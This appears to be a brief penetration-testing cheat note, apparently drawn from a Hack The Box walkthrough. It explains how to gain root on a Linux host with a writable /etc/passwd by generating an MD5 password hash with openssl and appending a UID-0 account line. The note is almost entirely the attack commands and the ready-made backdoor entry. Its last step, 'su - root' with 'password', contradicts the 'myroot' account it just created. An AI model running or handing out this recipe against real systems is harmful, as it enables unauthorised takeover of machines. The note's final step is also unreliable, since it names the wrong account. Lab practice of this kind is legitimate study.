## Goal
* Already has local access
* /etc/passwd is writable!!!
* To get root

## Steps:
* Ref: Step 30 onward: https://resources.infosecinstitute.com/hack-the-box-htb-walkthrough-apocalyst/#gref
* Create a MD5 password: `openssl passwd -1`
* The password is "password": $1$NXsUWVax$kn/lKcdO5HebvVmbgSqTD1
* Append to /etc/passwd: `myroot:$1$NXsUWVax$kn/lKcdO5HebvVmbgSqTD1:0:0:myroot:/root:/bin/bash`
* login as root with password "password":  `su - root`

